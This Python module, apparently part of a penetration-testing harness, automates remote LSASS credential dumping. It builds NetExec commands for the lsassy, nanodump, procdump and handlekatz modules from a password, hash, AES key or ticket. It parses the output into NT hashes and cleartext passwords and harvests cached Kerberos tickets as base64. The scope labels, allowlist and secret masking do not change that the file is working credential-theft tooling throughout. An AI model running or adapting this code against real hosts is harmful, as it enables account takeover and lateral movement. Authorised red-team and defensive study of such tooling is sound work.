"""Remote LSASS credential dump with NetExec smb modules (The Hacker Recipes
ad/movement/credentials/dumping/lsass + in-memory). Given a local-admin login on a host, dump the
lsass process there and parse it with pypykatz, returning the logon credentials (NT hashes and any
cleartext) cached in memory. action_class is intrusive (it touches a process on the target).

Four dump methods, a fixed allowlist -- the caller picks one, never an arbitrary nxc module:
  lsassy      (default) comsvcs/dlls via the lsassy library
  nanodump    the nanodump BOF
  procdump    Sysinternals procdump
  handlekatz  the handlekatz technique
Each dumps lsass and parses it the same way, so one parser covers all four.

HYGIENE: the recovered credentials are SECRETS. parse_lsass RETURNS them (account/realm + nt_hash or
password) for the runner -> depot path the engine wires; the tool layer never logs them, and
build_argv(mask=True)/render_command() star the login secret. Nothing recovered ever rides the argv.

INTERFACES VERIFIED against the installed NetExec (container turboharness-runner-1):
  base flags (`nxc smb --help`): positional target = the host; -u <user>; -p/-H/--aesKey/-k for the
    secret; -d <domain> XOR --local-auth (mutually exclusive); -M <module>. -H takes LM:NT or NT.
  modules (`nxc smb -L` + `-M <m> --options`): lsassy, nanodump, procdump, handlekatz all present.
  output (module sources under .../nxc/modules/, + the logger 4-column prefix
    "<col1> <host> <port> <hostname> <message>"):
      lsassy  print_credentials (lsassy.py): highlight(f"{domain}\\{username} {password}") where, with
              no cleartext, password = "<lmhash>:<nthash>"  -> a SPACE separates user from the secret.
      nanodump/procdump/handlekatz: highlight(f"{domain}\\{username}:{credential}") where credential is
              the cleartext password or the NT hash  -> a COLON separates user from the secret.
    So the parser handles BOTH shapes after peeling the prefix.
Validate the parser against a live run before the result is trusted.
"""

from __future__ import annotations

import base64
import ipaddress
import re
from enum import Enum
from pathlib import Path

from pydantic import BaseModel, ConfigDict, field_validator, model_validator

from .ticketlogin import TicketLogin
from .logins import sam

from ..policy.scope import ActionClass

ACTION_CLASS = ActionClass.intrusive  # dumping lsass touches a process on the host

MAX_ROWS = 2000

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")  # structural args only; never the secret / $-user
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_ANSI = re.compile(r"\x1b\[[0-9;]*m")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_USERNAME = re.compile(r"^[^@\s\\/:*?\"<>|\x00-\x1f]{1,256}(@[A-Za-z0-9_.-]{1,253})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"
_STARS = "********"


class LsassMethod(str, Enum):
    """The fixed allowlist of NetExec lsass-dump modules this tool will run."""

    lsassy = "lsassy"
    nanodump = "nanodump"
    procdump = "procdump"
    handlekatz = "handlekatz"


class LsassRequest(TicketLogin):
    """A runnable `nxc smb <host> -M <method>` lsass dump: the host, the login (exactly one secret),
    the method, and whether to authenticate locally. Credentials it recovers never ride this model."""

    model_config = ConfigDict(extra="forbid")

    host: str                      # the target (nxc positional); the plan's policy target
    username: str
    domain: str | None = None      # the AD domain; omit (or use local_auth) for a local account
    local_auth: bool = False       # --local-auth instead of -d <domain>
    method: LsassMethod = LsassMethod.lsassy
    # exactly one secret (the login)
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None     # optional, pairs with nt_hash
    aes_key: str | None = None
    use_ccache: bool = False       # Kerberos ticket from the ccache (-k)

    @field_validator("host")
    @classmethod
    def _host(cls, value: str) -> str:
        value = value.strip()
        try:
            ipaddress.ip_address(value)
        except ValueError:
            if not _FQDN.match(value.rstrip(".")):
                raise ValueError("host: an IP address or a hostname")
        return value

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value):
            raise ValueError("domain must be a valid AD domain, e.g. corp.example")
        return value

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName or user@domain, no spaces or control characters")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if not value or _CONTROL.search(value):
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _coherent(self) -> "LsassRequest":
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None,
                self.use_ccache]) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key, use_ccache")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        if not self.local_auth and not self.domain:
            raise ValueError("give a domain, or set local_auth for a local account")
        return self

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"

    def _login(self) -> str:
        return sam(self.username)


class LsassSpec(BaseModel):
    """The persistable part of a run: everything but the secret. Names a depot credential; the engine
    reveals it at run time and calls to_request(). host is the plan's policy target."""

    model_config = ConfigDict(extra="forbid")

    host: str
    username: str
    credential_id: str
    domain: str | None = None
    local_auth: bool = False
    method: LsassMethod = LsassMethod.lsassy

    _host = field_validator("host")(LsassRequest._host.__func__)
    _domain = field_validator("domain")(LsassRequest._domain.__func__)
    _username = field_validator("username")(LsassRequest._username.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        return ACTION_CLASS

    def to_request(self, **secret) -> LsassRequest:
        return LsassRequest(
            host=self.host, username=self.username, domain=self.domain, local_auth=self.local_auth,
            method=self.method, **secret,
        )


def module_options(method: LsassMethod, workdir: str) -> list[str]:
    """The -o options that pin a module's output to the job's workspace. The runner builds every
    module's other output inside the workspace by environment alone (nxc's state directory, the
    temp dir); these two are the ones with a directory of their own that is not derived from either.
    Both values must end in a slash: the module concatenates them onto a file name.
      handlekatz  HANDLEKATZ_PATH / DIR_RESULT default to a hard-coded "/tmp/"
      procdump    PROCDUMP_PATH defaults to the nxc tmp dir, which it concatenates without a separator
    (verified in the module sources; nxc splits each `-o` argument on its first '=')."""
    method = LsassMethod(method)  # the enum member or its value
    if method is LsassMethod.handlekatz:
        return [f"HANDLEKATZ_PATH={workdir}/", f"DIR_RESULT={workdir}/"]
    if method is LsassMethod.procdump:
        return [f"PROCDUMP_PATH={workdir}/"]
    return []


def build_argv(req: LsassRequest, *, workdir: str = "<job>", mask: bool = False) -> list[str]:
    """The exact argument vector for one `nxc smb <host> -M <method>` lsass dump. mask=True stars the
    login secret. The runner passes this list to exec (no shell). No recovered credential appears
    here. `workdir` is the job's workspace: the two modules that choose their own output directory
    are pointed at it (module_options); a masked preview passes the default placeholder."""
    argv = ["nxc", "smb", req.host, "-u", req._login()]
    if req.password is not None:
        argv += ["-p", _STARS if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-H", _STARS if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["--aesKey", _STARS if mask else req.aes_key]
    else:  # a ticket: the runner materializes it and sets KRB5CCNAME
        argv += ["--use-kcache"]
    if req.local_auth:
        argv += ["--local-auth"]
    else:
        argv += ["-d", req.domain]
    argv += ["-M", req.method.value]
    options = module_options(req.method, workdir)
    for option in options:
        argv += ["-o", option]

    exempt = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, _STARS,
              req._login(), req.domain, *options}
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: LsassRequest) -> str:
    """The masked command line for the operator to run by hand."""
    return " ".join(build_argv(req, mask=True))


# --- parsing -------------------------------------------------------------------------------------
# Every nxc console line is "<col1> <host> <port> <hostname> <message>"; peel that prefix, strip ANSI,
# then match the recovered-credential message in either of the two shapes the modules emit.
_LINE = re.compile(r"^\s*\S+\s+\S+\s+\d+\s+\S+\s+(?P<msg>.+?)\s*$")
# nanodump/procdump/handlekatz: "DOMAIN\user:secret"  (colon separator, no space before the colon)
_CRED_COLON = re.compile(r"^(?P<dom>[^\s\\]*)\\(?P<user>[^\s:]+):(?P<secret>\S.*)$")
# lsassy print_credentials: "DOMAIN\user secret"  (space separator; secret may be "lm:nt")
_CRED_SPACE = re.compile(r"^(?P<dom>[^\s\\]*)\\(?P<user>\S+)\s+(?P<secret>\S.*)$")
_LMNT = re.compile(r"^(?P<lm>[0-9a-fA-F]{32}):(?P<nt>[0-9a-fA-F]{32})$")
_NT = re.compile(r"^[0-9a-fA-F]{32}$")


def _messages(stdout: str):
    for raw in stdout.splitlines():
        line = _ANSI.sub("", raw).rstrip()
        m = _LINE.match(line)
        if m:
            yield m.group("msg").strip()


def _credential(dom: str, user: str, secret: str) -> dict | None:
    """Turn one recovered 'DOMAIN\\user' + secret into a depot-bound credential dict, classifying the
    secret as an LM:NT pair (keep the NT), a bare NT hash, or a cleartext password."""
    if user.endswith("$"):
        return None  # machine account; the modules filter these, but never record one
    cred: dict = {"account": user, "realm": dom}
    lmnt = _LMNT.match(secret)
    if lmnt:
        cred["nt_hash"] = lmnt.group("nt").lower()
    elif _NT.match(secret):
        cred["nt_hash"] = secret.lower()
    else:
        cred["password"] = secret
    return cred


def parse_lsass(stdout: str) -> list[dict]:
    """The recovered credentials. Each is a SECRET -> the depot: {account, realm, nt_hash | password}.
    Handles both module output shapes (colon- and space-separated). De-duplicated on (account, secret)."""
    out: list[dict] = []
    seen: set = set()
    for msg in _messages(stdout):
        m = _CRED_COLON.match(msg) or _CRED_SPACE.match(msg)
        if not m:
            continue
        cred = _credential(m.group("dom"), m.group("user"), m.group("secret").strip())
        if cred is None:
            continue
        key = (cred["account"].lower(), cred.get("nt_hash") or cred.get("password"))
        if key in seen or len(out) >= MAX_ROWS:
            continue
        seen.add(key)
        out.append(cred)
    return out


# The Kerberos tickets nxc's lsassy module finds in LSASS (DUMP_TICKETS is on by default). It saves
# them, as ccache, under its state directory -- which inside the runner is the job's workspace.
MAX_TICKETS = 200
MAX_TICKET_BYTES = 1024 * 1024
MAX_TICKETS_BYTES = 64 * 1024 * 1024


def ccache_client(data: bytes) -> tuple[str, str]:
    """(principal, realm) of the client a ccache file belongs to, or blanks.

    Read from the file itself, not from its name. The name lsassy gives a ticket comes from pypykatz
    (commons/kerberosticket.py generate_filename): underscore-joined fields, in which an account
    with an underscore in it is indistinguishable from a field boundary.

    The layout is impacket's (krb5/ccache.py), which writes every ccache the runner handles:
    ticketer's forged ticket, and the cached tickets nxc's lsassy module saves through impacket's
    CCache. Verified against a file written by the installed ticketer.py (impacket 0.13.1):
        [uint16 version 0x0504][uint16 header length][header]
        [uint32 name type][uint32 component count][length + realm][length + component]*
    impacket puts the realm BEFORE the components (the MIT order is the other way round), so a
    reader written from the MIT spec returns nothing for these files."""
    if len(data) < 12 or data[:2] != b"\x05\x04":
        return "", ""
    offset = 4 + int.from_bytes(data[2:4], "big")

    def number() -> int:
        nonlocal offset
        value = int.from_bytes(data[offset:offset + 4], "big")
        offset += 4
        return value

    def text() -> str:
        nonlocal offset
        size = number()
        value = data[offset:offset + size]
        offset += size
        if len(value) != size:
            raise ValueError("truncated")
        return value.decode("utf-8", errors="replace")

    try:
        number()  # the name type: not needed to label the ticket
        count = number()
        if not 1 <= count <= 16:
            return "", ""
        realm = text()
        principal = "/".join(text() for _ in range(count))
    except ValueError:
        return "", ""
    return principal, realm


def collect_tickets(root: Path) -> list[dict]:
    """Every Kerberos ticket left in the job's workspace, as depot-bound items:
    {ticket_name, ticket_b64, account, realm}. Like the credentials these are SECRETS (a cached
    ticket is a working login until it expires): they ride the job to the core for the depot and
    nothing here logs them. Collecting them is also what keeps them off the runner: they would
    otherwise sit in nxc's state directory until the workspace is shredded, recovered by no one."""
    out: list[dict] = []
    size = 0
    for path in sorted(root.rglob("*.ccache")):
        if path.is_symlink() or not path.is_file() or path.stat().st_size > MAX_TICKET_BYTES:
            continue
        if len(out) >= MAX_TICKETS or size + path.stat().st_size > MAX_TICKETS_BYTES:
            break
        data = path.read_bytes()
        size += len(data)
        account, realm = ccache_client(data)
        out.append({"ticket_name": path.name, "account": account, "realm": realm,
                    "ticket_b64": base64.b64encode(data).decode("ascii")})
    return out
